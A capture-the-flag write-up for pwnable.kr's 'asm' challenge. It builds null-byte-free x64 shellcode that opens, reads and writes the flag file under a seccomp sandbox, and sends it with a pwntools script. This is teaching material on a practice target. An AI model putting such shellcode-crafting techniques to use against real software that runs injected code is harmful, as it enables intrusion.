# asm
**Tier**: toddlers-bottle  
**Points:** 6pts  
**Vulnerability:** N/A  
**Concepts:** Shellcode, x64 Assembly  
**Date:** 2026-12-30

> Mommy! I think I know how to make shellcode  
> [asm - pwnable.kr](https://pwnable.kr/play/58)

## 1. Recon

### 1.1. Basic Analysis

The source code (`asm.c`) opens a secure computing environment, restricting all 
system calls except for `open`, `read`, `write`, and `exit`. With these 
restrictions in mind, the challenge asks for a shellcode which prints out the
flag.

```c
#define LENGTH 128

void sandbox(){
    scmp_filter_ctx ctx = seccomp_init(SCMP_ACT_KILL);
    if (ctx == NULL) {
        printf("seccomp error\n");
        exit(0);
    }

    seccomp_rule_add(ctx, SCMP_ACT_ALLOW, SCMP_SYS(open), 0);
    seccomp_rule_add(ctx, SCMP_ACT_ALLOW, SCMP_SYS(read), 0);
    seccomp_rule_add(ctx, SCMP_ACT_ALLOW, SCMP_SYS(write), 0);
    seccomp_rule_add(ctx, SCMP_ACT_ALLOW, SCMP_SYS(exit), 0);
    seccomp_rule_add(ctx, SCMP_ACT_ALLOW, SCMP_SYS(exit_group), 0);

    if (seccomp_load(ctx) < 0) {
        seccomp_release(ctx);
        printf("seccomp error\n");
        exit(0);
    }
    seccomp_release(ctx);
}

char stub[] = "\x48\x31\xc0\x48\x31\xdb\x48\x31\xc9\x48\x31\xd2\x48\x31\xf6\x48\x31\xff\x48\x31\xed\x4d\x31\xc0\x4d\x31\xc9\x4d\x31\xd2\x4d\x31\xdb\x4d\x31\xe4\x4d\x31\xed\x4d\x31\xf6\x4d\x31\xff";
unsigned char filter[256];

int main(int argc, char* argv[]) {
    setvbuf(stdout, 0, _IONBF, 0);
    setvbuf(stdin, 0, _IOLBF, 0);

    printf("Welcome to shellcoding practice challenge.\n");
    printf("In this challenge, you can run your x64 shellcode under SECCOMP sandbox.\n");
    printf("Try to make shellcode that spits flag using open()/read()/write() systemcalls only.\n");
    printf("If this does not challenge you. you should play 'asg' challenge :)\n");

    char* sh = (char*)mmap(0x41414000, 0x1000, 7, MAP_ANONYMOUS | MAP_FIXED | MAP_PRIVATE, 0, 0);
    memset(sh, 0x90, 0x1000);
    memcpy(sh, stub, strlen(stub));

    int offset = sizeof(stub);
    printf("give me your x64 shellcode: ");
    read(0, sh+offset, 1000);

    alarm(10);
    chroot("/home/asm_pwn");	// you are in chroot jail. so you can't use symlink in /tmp
    sandbox();
    ((void (*)(void))sh)();
    return 0;
}
```

The program starts by mapping 4096 bytes of memory at `0x41414000` with read, 
write, and execute permissions. It then fills this space with the `NOP` 
operation (`0x90`), which essentially tells the CPU to do nothing and move to
the next instruction[^intel-v2]. Following this, it inserts the `stub` variable
to the beginning of `sh`. 

```bash 
$ printf '\x48\x31\xc0\x48\x31 ... \x31\xf6\x4d\x31\xff' > stub.bin
$ objdump -D -b binary -m i386:x86-64 stub.bin

stub.bin:     file format binary


Disassembly of section .data:

0000000000000000 <.data>:
   0:	48 31 c0             	xor    %rax,%rax
   3:	48 31 db             	xor    %rbx,%rbx
   6:	48 31 c9             	xor    %rcx,%rcx
   9:	48 31 d2             	xor    %rdx,%rdx
   c:	48 31 f6             	xor    %rsi,%rsi
   f:	48 31 ff             	xor    %rdi,%rdi
  12:	48 31 ed             	xor    %rbp,%rbp
  15:	4d 31 c0             	xor    %r8,%r8
  18:	4d 31 c9             	xor    %r9,%r9
  1b:	4d 31 d2             	xor    %r10,%r10
  1e:	4d 31 db             	xor    %r11,%r11
  21:	4d 31 e4             	xor    %r12,%r12
  24:	4d 31 ed             	xor    %r13,%r13
  27:	4d 31 f6             	xor    %r14,%r14
  2a:	4d 31 ff             	xor    %r15,%r15
```

Converting the sequence of hexadecimal values in `stub` yields the instructions 
shown above. Essentially, the source code injects these instructions at the 
start of `sh`, effectively clearing the values of all general-purpose registers, 
except for the stack pointer (`rsp`). Finally, the source code reads user input
and appends it to the `sh` variable, after the instructions from `stub`. The 
program then ends by invoking `sh`, executing the machine instructions the 
variable holds.

The execution of `sh` takes place under a secure computing environment, as seen
in the `sandbox` function. The challenge enforces restrictions that disable the
use of any other `syscall`s aside from `read`, `write`, `open`, `exit`, and 
`exit_group`.

### 1.2. Shellcode

While the term **shellcode** originated from payloads designed to spawn a shell
which lets the attacker execute commands interactively, modern usage loosely
defines shellcode as any string of bytes which execute a sequence of 
instructions designed for a specific architecture executed directly in 
memory[^coresecurity-shellcode][^ctfrecipes-shellcode]. 

In some cases, a program may result in bugs due to bad characters such as 
null-bytes (`0x00`) and newlines (`0x0A`) to name a few[^ctfrecipes-shellcode]. 
As such, a challenge in writing shellcode is ensuring that the instructions used
do not result in null-bytes. For example, invoking `mov $1, %rax` would result
in the bytes `48 c7 c0 01 00 00 00`, whereas using the subregisters depending on
the value such as `mov $1, %al` would result in a cleaner string of bytes 
`b0 01`.

Another challenge would be that the use of `.data` sections would introduce
relocation and layout assumptions. So unless we know the exact memory addresses,
referencing a `.data` symbol will read from the wrong memory address. 

In the case of this challenge, shellcode is referred to as the sequence of 
bytes we pass to the binary, which it executes as machine instructions. While 
the program is very forgiving in terms of bad characters, it would be in our
best interest to practice writing clean shellcode.

### 1.3. Conclusion

Since we know that the filename of the flag is 
`this_is_pwnable.kr_flag_file_please_read_this_file.sorry_the_file_name_is_very_loooooooooooooooooooooooooooooooooooooooooooooooooooooooooooooooooooooooooooo0000000000000000000000000ooooooooooooooooooooooo000000000000o0o0o0o0o0o0ong`,
and we are also aware of the constraints that the challenge has imposed, we 
must then write a shellcode which uses only the permitted syscalls.

## 2. Exploit

Similar to how we would `read` from the file and `write` to the standard output
in C, assembly would pretty much be the same. Our assembly code will be divided 
into three main sections:

1. Using `open` to obtain the file descriptor for the flag file
2. Using `read` to read the contents of the file descriptor to a buffer
3. Using `write` to write the buffer to the standard output

Before writing the first section, we start by defining our start symbol:

```asm 
.globl _start
_start:
```

### 2.1. Shellcode Crafting

#### 2.1.1. Open

Similar to C's `read` function, the `open` system call takes a filename along 
with flags, with the addition of a mode argument which is only used if the flag 
is set to `O_CREAT`. The file descriptor obtained is returned in the `rax` 
register.

Since we won't be using a `.data` section, we have to make use of the stack
instead to store the *long* filename of the flag. This would be a very tedious
process if done manually since we have to convert the string into a reversed 
order of 8-byte hexadecimal values in little-endian order. As such, a script
would help immensely for this task.

```python 
import sys

if len(sys.argv) < 2:
    print("usage: python str_to_stack.py [string]")
    sys.exit(1)

# null-terminate string since open() reads until a null-byte
raw_bytes = sys.argv[1].encode('ascii') + b'\x00'
hex_values = []

for i in range(0, len(raw_bytes), 8):
    chunk = raw_bytes[i:i + 8].ljust(8, b'\x00')
    val = int.from_bytes(chunk, byteorder='little')
    hex_values.append(f"0x{val:016x}")

print("=" * 32)
print(f"Length: {len(raw_bytes)}".center(32))
print("=" * 32)
for h in reversed(hex_values):
    print(f"mov ${h}, %rax")
    print(f"push %rax")
```

The Python script above takes a string as an argument, cuts it up into groups
of eight, encodes it in little-endian hexadecimal bytes, and prints it out 
prefixed with the `mov` instruction to `rax` in reverse order. 

```bash 
$ python str_to_stack.py this_is_pwnable.kr_flag_file_please_read_this_file...
===============================
          Length: 232
================================
mov $0x00676e6f306f306f, %rax
push %rax
mov $0x306f306f306f306f, %rax
push %rax
...
mov $0x2e656c62616e7770, %rax
push %rax
mov $0x5f73695f73696874, %rax
push %rax
```

Now, we can simply paste this in our assembly file.

```asm 
    ...
	mov $0x2e656c62616e7770, %rax
	push %rax
	mov $0x5f73695f73696874, %rax
	push %rax

    # -- open file --
    # 0x2 open:
    # - rdi = const char *filename
    # - rsi = int flags
    # - rdx = umode_t mode (optional)
    xor %rax, %rax  # clear syscall slot
    mov $0x2, %al   # open() syscall
    mov %rsp, %rdi  # *filename = stack pointer
    xor %rsi, %rsi  # clear flags slot; flags = 0 (readonly)
    syscall

    # -- filename cleanup --
    xor %rcx, %rcx  # clear intermediate register
    mov $232, %cl   # intermediate register to avoid null-bytes
	add %rcx, %rsp  # move stack pointer 232 bytes back
```

On top of pushing the string onto the stack, we supply the appropriate
arguments to each register according to the signature of the `open` system call.
Following its invocation, stack pointer clean up is also performed by rewinding
the stack pointer back to where the string begins.

Note that the `open` system call here does not account for errors to simplify
things. The server would throw an error if it were to fail anyways.

#### 2.1.2. Read

```asm 
    ...
    # -- buffer allocation --
    mov $32, %cl    # intermediate register to avoid null-bytes
	sub %rcx, %rsp  # allocate 32 bytes on stack
```

The `read` section starts by allocating 32 bytes on stack, which will be used to
hold the contents of the flag file.

```asm 
    ...
    # -- read to buffer --
    # 0x0 read:
    # - rdi: unsigned int fd 
    # - rsi: char *buf
    # - rdx: size_t count
    mov %rax, %rdi  # fd = file descriptor from open()
    xor %rax, %rax  # clear syscall slot; read() syscall
    mov %rsp, %rsi  # *buf = stack pointer
    xor %rdx, %rdx  # clear count slot
    mov $32, %dl    # count = 32 bytes
    syscall
```

Following the allocation, the `read` system call is invoked with appropriate
arguments, using the file descriptor returned from the previous section.

#### 2.1.3. Write

```asm
    # -- write buffer to stdout --
    # 0x1 write:
    # - rdi: unsigned int fd 
    # - rsi: const char *buf
    # - rdx: size_t count
    mov %rax, %rdx  # count = N bytes read from read()
    xor %rax, %rax  # clear syscall slot
    mov $1, %al     # write() syscall
    xor %rdi, %rdi  # clear fd slot
    mov $1, %dil    # fd = stdout
    mov %rsp, %rsi  # *buf = stack pointer
    syscall
```

Finally, the main flow ends with the `write` system call invocation, which uses 
the byte count returned by `read` to cleanly print out the flag to the standard
output.

#### 2.1.4. Exit

```asm 
    # exit
    xor %rax, %rax
    mov $0x3c, %al
    xor %rdi, %rdi
    syscall
```

The shellcode terminates by invoking the `exit` system call at the end.

### 2.2. Capturing the flag

#### 2.2.1. Assembly to bytes

Since we are meant to send the program as a sequence of bytes, we then compile
the assembly source code into an object file, and then extract only the `.text`
section as a binary dump. The GNU assembler (`as`) automatically assembles 
instructions into the `.text` section if no section directive is specified, so
our shellcode would be fine even if we didn't explicitly write the `.text` 
section directive[^mit-gnu-as].

```bash 
$ as --64 shellcode.asm -o shellcode.o
$ objcopy -O binary -j .text shellcode.o shellcode.bin
```

The first command assembles our source code into an object file, while the 
second command copies the contents of the object file's `.text` section in
binary format to `shellcode.bin`.

### 2.2.2. Sending the shellcode

```python 
from pwn import *

io = remote("pwnable.kr", 10015)

io.recvuntil(b"give me your x64 shellcode: ")

shellcode = open("./shellcode.bin", "rb").read()
io.send(shellcode)

print(io.recvall().decode('utf-8').strip())
```

With the shellcode in place, we establish a remote connection to the server,
read the contents of `shellcode.bin`, and send it over to the server.

Finally, we capture the flag by running the script above:

```bash
$ python exploit.py
[+] Opening connection to pwnable.kr on port 10015: Done
[+] Receiving all data: Done (31B)
[*] Closed connection to pwnable.kr port 10015
[REDACTED]
```

## 3. References

[^coresecurity-shellcode]: [Core Security - The Shellcode Generation](https://www.coresecurity.com/sites/default/files/private-files/publications/2016/05/TheShellcodeGeneration.pdf)  
[^ctfrecipes-shellcode]: [The CTF Recipes - Shellcode](https://www.ctfrecipes.com/pwn/stack-exploitation/arbitrary-code-execution/arbitrary-code-execution)  
[^intel-v2]: [Intel® 64 and IA-32 Architectures Software Developer’s Manual - Volume 2 (2A, 2B, 2C, & 2D): Instruction Set Reference, A-Z](https://cdrdv2.intel.com/v1/dl/getContent/671110)  
[^mit-gnu-as]: [MIT GNU - Using as: Sections and Relocation](https://web.mit.edu/gnu/doc/html/as_4.html)
